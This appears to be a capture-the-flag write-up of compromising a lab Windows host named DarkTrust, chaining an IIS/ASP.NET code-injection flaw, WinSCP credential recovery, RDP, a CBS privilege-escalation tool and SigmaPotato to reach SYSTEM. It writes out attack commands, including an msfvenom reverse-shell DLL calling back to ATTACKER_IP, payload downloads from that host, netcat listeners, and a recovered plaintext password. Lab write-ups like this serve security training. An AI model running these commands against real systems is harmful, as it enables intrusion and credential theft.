## 1. Initial Enumeration

I began with a full TCP port scan to identify the services exposed by the target:

```bash
sudo nmap <TARGET_IP> -p- --min-rate 5000
```

The scan identified two open ports:

```text
PORT     STATE SERVICE
443/tcp  open  https
3389/tcp open  ms-wbt-server
```

Port `443` suggested an HTTPS web application, while port `3389` is commonly used by Remote Desktop Protocol. I first focused on the web service because it was directly accessible without credentials, while keeping RDP in mind as a possible route if credentials could be recovered.

I followed up with service-version detection and the default NSE scripts:

```bash
sudo nmap <TARGET_IP> -p443,3389 -sV -sC
```

![NMAP Enumeration](Images/Image1.png)


The certificate's common name and the RDP information both identified the host as `DarkTrust`. The web service was running IIS 10.0, and the HTTP title was `DarkTrust Advisory`.

## 2. Inspecting the IIS Response

Before investigating the application itself, I checked the HTTP response headers:

```bash
curl https://<TARGET_IP> -I --insecure
```

The server returned:

![HTTP response headers](Images/Image2.png)

The `X-AspNet-Version` and `X-Powered-By` headers indicated that the application was using ASP.NET on the .NET Framework. That was an important clue because I had recently come across research describing **CVE-2026-142748**, also known as **NemesIIS**.

NemesIIS is a code-injection vulnerability in the classic ASP.NET dynamic compilation pipeline. Specially crafted URL paths can interfere with generated ASP.NET compiler directives and cause attacker-controlled code to be compiled and executed. The issue affects classic ASP.NET on .NET Framework; it is not the same as an ASP.NET Core vulnerability. See the [NemesIIS research](https://www.slcyber.io/research/nemesiis-writeup) and the [CERT-EU advisory](https://cert.europa.eu/publications/security-advisories/2026-024/).

The headers alone did not prove that the target was vulnerable, so I moved on to testing the specific issue.

## 3. Validating CVE-2026-142748 (NemesIIS)

I found a proof of concept for the vulnerability:

- [CVE-2026-142748 PoC repository](https://github.com/dinosn/CVE-2026-142748)

I ran its validation mode against the HTTPS service:

```bash
python3 poc.py --target https://<TARGET_IP> --insecure --verbose
```

The test reported that the target was vulnerable.

The original PoC was designed to confirm the issue by returning a marker. For the next stage, I modified it so that the injected VB.NET code could read a command from a custom HTTP request header and return the command's standard output in the HTTP response.

I saved this modified version as `nemesiis.py`.

**Custom script:** [nemesiis.py](tools/nemesiis.py)

I modified the original NemesIIS PoC by dinosn to add command-execution functionality. This allowed me to execute commands on the target and verify the initial access context.

I tested command execution with:

```bash
python3 nemesiis.py --target https://<TARGET_IP> --insecure --cmd "whoami" --verbose
```

The response included:

```text
darktrust\svc_web
```

This confirmed unauthenticated command execution in the context of the IIS application pool identity, `DARKTRUST\svc_web`.

## 4. Switching to a File-Reading Variant

The command-execution modification was useful for proving access, but during testing I found it unreliable. After several iterations, I changed the injected code to use `System.IO.File.ReadAllText()` instead of launching a process.

I saved this variant as `nemesiisreadonly.py`.

**Custom script:** [nemesiisreadonly.py](tools/nemesiisreadonly.py)

Since command execution was unreliable, I developed this alternative version to read files from the target system.

The script retained the `--cmd` command-line option and the `X-Cmd` header, but in this modified version the header value was interpreted as a **file path**, not a command to execute. The injected code read that file and returned its contents in the HTTP response. This made the variant useful for reading configuration files, even though it no longer provided command execution.

I used it to retrieve the WinSCP configuration file and redirected the verbose output to a local text file:

```bash
python3 nemesiisreadonly.py --target https://<TARGET_IP> --insecure --cmd "C:\Program Files\WinSCP\WinSCP.ini" --verbose > winscp.ini
```

Reviewing the output revealed a saved WinSCP session for Sarah:

![WinSCP saved session ](Images/Image3.png)

This was a useful pivot. The configuration disclosed a saved username, destination hostname, and an obfuscated password. I now had a candidate set of credentials to investigate for access through the RDP service discovered during the initial scan.

## 5. Recovering the WinSCP Password

WinSCP can store passwords in its configuration file using a reversible obfuscation scheme. This is not equivalent to secure password hashing: if the relevant session details are available, the stored value can be recovered.

In this session block, the username and hostname were both visible:

```text
UserName: sarah
HostName: dc.darktrust.htb
```

I installed a utility to extract the saved password:

```bash
pipx install WinSCPPasswdExtractor
```

I copied the relevant `WinSCP.ini` contents into a local file and ran the extractor:

```bash
WinSCPPasswdExtractor --path winscp.ini
```

The tool decoded the stored value and returned Sarah's password.

![Sarah's password](Images/Image4.png)

The important lesson here was that the initial IIS foothold did not need to be interactive or highly privileged to be useful. Reading an application-accessible configuration file exposed credentials that could be reused to access another service.

## 6. Connecting Through RDP

Since port `3389` was open, I tried the recovered Sarah credentials over RDP:

```bash
xfreerdp /v:<TARGET_IP> /u:sarah /p:"eHZGymcLkQnN7!"
```

The login succeeded. After connecting, the system initialized SConfig. From its welcome screen, I selected:

```text
15) Exit to command line (PowerShell)
```

![SConfig option](Images/Image5.png)

This provided a PowerShell command prompt in Sarah's interactive logon session.

The RDP pivot was important for the next stage: the privilege-escalation technique I investigated depended on an interactive logon context, which the original IIS service account did not provide.

## 7. Validating CVE-2026-88235 (TrustFall)

With an interactive session established, I investigated **CVE-2026-88235**, also referred to as **TrustFall**, a local elevation-of-privilege issue involving Windows Component-Based Servicing (CBS).

The vulnerability concerns an unintended proxy or confused-deputy behavior in the servicing stack. The DAEDALUS-CBS project provides a utility to check and exercise the CBS external-transformer functionality in an authorized lab environment.

- [DAEDALUS-CBS project](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS)
- [CVE-2026-88235 overview](https://www.openadvisories.org/vuln/CVE-2026-88235)

I downloaded the prebuilt utility to my attacking machine:

```bash
wget https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS/raw/main/build/daedalus_cbs.exe
```

Then I started a simple HTTP server to transfer it to the target:

```bash
python3 -m http.server 8080
```

From the target's PowerShell session, I downloaded the executable:

```powershell
wget http://<ATTACKER_IP>:8080/daedalus_cbs.exe -OutFile C:\Users\sarah\Desktop\daedalus_cbs.exe -UseBasicParsing
```

I ran its check function:

```powershell
.\daedalus_cbs.exe check
```

![Daedalus check](Images/Image6.png)

The check reported that the target supported the primitive required by the tool. I then used the utility's `copy` operation to stage a DLL in the protected WBEM directory.

> **Version-validation caveat:** The target reported Windows product version `10.0.26100.33296`. Public affected-product summaries for CVE-2026-88235 list specific Windows releases, including Windows 11 23H2, but do not clearly establish applicability to every system reporting build `26100`. The Nmap/RDP version string also does not identify the exact Windows edition by itself. In this walkthrough, the evidence for using the CBS primitive is the result returned by the lab's `daedalus_cbs.exe check`; do not generalize that result to other build numbers without checking the exact Windows edition, servicing state, and current Microsoft advisory.

## 8. Staging the DLL and Obtaining NETWORK SERVICE

For the next step, I generated a Windows x64 reverse shell DLL using `msfvenom`:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=9001 -f dll -o tzres.dll
```

I served the DLL from my attacking machine:

```bash
python3 -m http.server 8080
```

Then I downloaded it to Sarah's desktop:

```powershell
wget http://<ATTACKER_IP>:8080/tzres.dll -OutFile C:\Users\sarah\Desktop\tzres.dll
```

Using DAEDALUS-CBS, I staged the DLL into the protected directory:

```powershell
.\daedalus_cbs.exe copy --src C:\Users\sarah\Desktop\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
```

I opened a listener on the attacking machine:

```bash
nc -nvlp 9001
```

The next step was to trigger the DLL load through the WBEM service. In this environment, `WmiPrvSE.exe` loaded `tzres.dll` when a WMI query was executed. I triggered that activity with:

```powershell
systeminfo
```

Alternatively, the following WMI query can be used:

```powershell
Get-WmiObject Win32_OperatingSystem
```

The command returned an error, but the DLL load was enough to establish the reverse connection. The resulting shell identified itself as:

![DLL shell](Images/Image7.png)

I now had code execution as `NT AUTHORITY\NETWORK SERVICE`.

## 9. Checking Privileges and Escalating to SYSTEM

Before choosing the next escalation method, I checked the privileges available to the current account:

```cmd
whoami /priv
```

![Network service privileges](Images/Image8.png)

The relevant entry was:

```text
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
```

`SeImpersonatePrivilege` is commonly relevant to Windows token-impersonation privilege-escalation techniques. Since this privilege was enabled, I chose SigmaPotato, a tool from the Potato family.

I downloaded the release to my attacking machine:

- [SigmaPotato release v1.2.6](https://github.com/tylerdotrar/SigmaPotato/releases/download/v1.2.6/SigmaPotato.exe)

I then transferred it to the target using the same temporary HTTP server:

```powershell
wget http://<ATTACKER_IP>:8080/SigmaPotato.exe -OutFile C:\TEMP\SigmaPotato.exe
```

I started a second listener for the final reverse shell:

```bash
nc -nvlp 9002
```

From the target, I ran SigmaPotato and supplied the callback address and port:

```powershell
C:\TEMP\SigmaPotato.exe --revshell <ATTACKER_IP> 9002
```

The listener received the new shell. I verified the identity:

```cmd
whoami
```

![System shell](Images/Image9.png)

The result was:

```text
nt authority\system
```

At this point, I had successfully escalated from the IIS application-pool account to an interactive Sarah session, then to `NETWORK SERVICE`, and finally to `SYSTEM`.

## 10. Retrieving the Flags

With SYSTEM-level access, I read the two flag files:

```powershell
type C:\Users\svc_web\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt
```

![User and root flags](Images/Image10.png)

Both flags were successfully retrieved.

---

## Attack Path Summary

1. Scanned the target and identified HTTPS on `443` and RDP on `3389`.
2. Identified IIS 10.0 and ASP.NET from the service scan and HTTP response headers.
3. Researched and validated CVE-2026-142748 (NemesIIS).
4. Modified the PoC to execute a command and confirmed execution as `DARKTRUST\svc_web`.
5. Created a file-reading variant and retrieved `WinSCP.ini`.
6. Recovered Sarah's saved WinSCP password and used it to authenticate over RDP.
7. Entered PowerShell through SConfig and checked the target for the CVE-2026-88235 CBS primitive.
8. Used DAEDALUS-CBS to stage a DLL in the protected WBEM directory.
9. Triggered the DLL load and obtained a shell as `NT AUTHORITY\NETWORK SERVICE`.
10. Confirmed that `SeImpersonatePrivilege` was enabled and used SigmaPotato to obtain `NT AUTHORITY\SYSTEM`.
11. Retrieved both flags.

## Key Takeaways

- **Headers can reveal the underlying application stack.** IIS and ASP.NET response headers provided a useful lead for vulnerability research.
- **A vulnerability check is stronger evidence than a version guess.** The NemesIIS PoC validated the initial attack path; the custom command mode then demonstrated the execution context.
- **Configuration files can expose reusable credentials.** The WinSCP session stored a recoverable password, turning a limited web foothold into an RDP login.
- **The context of execution matters.** The IIS application-pool account was not the same as an interactive user session. RDP provided the context needed for the subsequent CBS technique.
- **Enumerate token privileges before selecting a local escalation method.** The enabled `SeImpersonatePrivilege` made SigmaPotato a relevant final step.
- **Keep each stage's identity clear.** The chain moved through `DARKTRUST\svc_web`, Sarah's RDP session, `NT AUTHORITY\NETWORK SERVICE`, and finally `NT AUTHORITY\SYSTEM`.

## References

- [NemesIIS research - Searchlight Cyber](https://www.slcyber.io/research/nemesiis-writeup)
- [NemesIIS PoC](https://github.com/dinosn/CVE-2026-142748)
- [CERT-EU advisory: IIS and .NET Framework vulnerabilities](https://cert.europa.eu/publications/security-advisories/2026-024/)
- [DAEDALUS-CBS - CVE-2026-88235](https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS)
- [CVE-2026-88235 overview](https://www.openadvisories.org/vuln/CVE-2026-88235)
- [SigmaPotato v1.2.6](https://github.com/tylerdotrar/SigmaPotato/releases/tag/v1.2.6)
